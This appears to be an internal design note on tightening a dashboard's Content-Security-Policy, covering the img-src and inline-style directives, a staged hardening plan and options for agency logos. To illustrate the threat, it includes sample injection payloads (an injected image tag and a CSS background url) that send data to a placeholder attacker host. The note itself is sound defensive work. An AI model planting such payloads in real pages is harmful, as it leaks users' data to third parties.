# Dashboard CSP: what is open, why, and how to close it

Owner: C2 (render.yaml, apps/web). Origin: C4's nit on #967. Docs only: this changes no header.

## Where we are

`levyrail-web` (`render.yaml`, header rule `/*`):

```
default-src 'self'; script-src 'self' https://challenges.cloudflare.com;
frame-src https://challenges.cloudflare.com; connect-src 'self';
img-src 'self' data: https:; style-src 'self' 'unsafe-inline'; base-uri 'none';
form-action 'self'; object-src 'none'; frame-ancestors 'none'
```

The landing site that is deployed on Cloudflare Pages (`infra/landing/public/_headers`) is already
strict (`img-src 'self'`, `style-src 'self'`) and is not part of this list. The older
`levyrail-landing` service in `render.yaml` still has `style-src 'unsafe-inline'`; it goes away with
the Render clean-up in `docs/runbook/landing-cloudflare-pages.md` §G, so it is not worth a header change.

Two directives are wider than we would like on the dashboard:

| Directive                   | Why it is open today                                                                                                                                                                                                                                       | What it allows                                                                                                 |
| --------------------------- | ---------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | -------------------------------------------------------------------------------------------------------------- |
| `img-src https:`            | The white-label client report shows the agency's own logo (`logo_url`, F3 §3). The API stores only `https` URLs of at most 500 characters.                                                                                                                 | A GET to any https host, with the URL chosen by whoever can write markup that reaches an image or CSS `url()`. |
| `style-src 'unsafe-inline'` | Possibly the React `style` props (`ClientReport.tsx` sets `--accent`; `WalletEditor.tsx` sets `display: block`). **Not proven**: React applies `style` props through the CSSOM, which CSP does not block, so this may be left over from the first version. | Inline `<style>` blocks and `style=""` attributes in markup.                                                   |

## The one risk they make together

Each directive alone is a small risk. An injected `<img src="https://evil/?x">` needs only
`img-src https:`; the CSS path (`background:url(https://evil/?x)`, which can send attribute values
chosen by CSS selectors) needs both. So **if** an attacker ever gets HTML or CSS injected into a
dashboard page, data can leave to a host we do not control. `connect-src 'self'` and `script-src` do not stop that.

There is no known injection path today: `apps/web/src` has no `dangerouslySetInnerHTML`; React
escapes text; `accent_color` is validated as `#rrggbb` (API and web); `logo_url` is validated as an
https URL and only ever used as an `<img src>`; the report footer is rendered as text. This is
defence in depth, not a bug.

## How to close it (in this order, each step its own small PR)

1. **Find out whether `'unsafe-inline'` is needed at all.** Build `apps/web` and serve `dist` with
   the CSP above minus `'unsafe-inline'`. Click through the screens (sign-in, actions, policy,
   wallet, report with and without branding) and read the browser console for "Refused to apply
   inline style". This needs no staging, only a local static server that sends the header.
   - Console clean: remove `'unsafe-inline'` from `render.yaml`, and add an exact `style-src`
     assertion to `infra/test/render-blueprint.test.ts`. Today it pins `img-src`, `script-src`,
     `frame-src`, `connect-src` and `default-src` exactly, so nothing fails if `style-src` changes.
   - Something refused: replace that `style` prop with a class, or a CSS variable set through a
     class, and repeat.
   - Do not reach for a nonce or a hash: a static site has no per-response nonce, and hashes change
     on every build.
2. **Narrow `img-src` only after step 1.** Browsers enforce every CSP header they receive, so a
   second, wider rule for `/report*` could not widen the `/*` rule: the result is the
   intersection. Render matches header paths by glob, so `/*` cannot exclude one path (not
   verified against Render's docs: check before relying on it). Realistic options, each needing a
   decision (and an ADR if it changes the report or the API):
   - (a) Keep `https:` and accept the risk. Step 1 closes only the CSS path; the injected-`<img>`
     path stays open.
   - (b) Store the logo ourselves (upload, size and type limits, served from `'self'`), then use
     `img-src 'self' data:` with no outbound image request at all. This adds a surface (storage,
     content-type checks, SVG scripts), so it is a feature, not a header change.
   - (c) Proxy the logo through the API: avoid unless the fetch is hardened against SSRF.

   Recommendation: (a) until a customer asks for a stricter policy, then (b).

3. **Add `Content-Security-Policy-Report-Only` with a `report-uri`** only when there is somewhere
   to receive the reports; until then it would only add noise.

## Not on this list

- `frame-src https://challenges.cloudflare.com` and `script-src https://challenges.cloudflare.com`:
  required by Turnstile (ADR-005 §2.6), the only third party.
- `form-action 'self'` on the dashboard: OAuth sign-in posts to our own API route, which then redirects
  to the provider. Some browsers also apply `form-action` to that redirect, so test a real Google and
  GitHub sign-in before touching it.
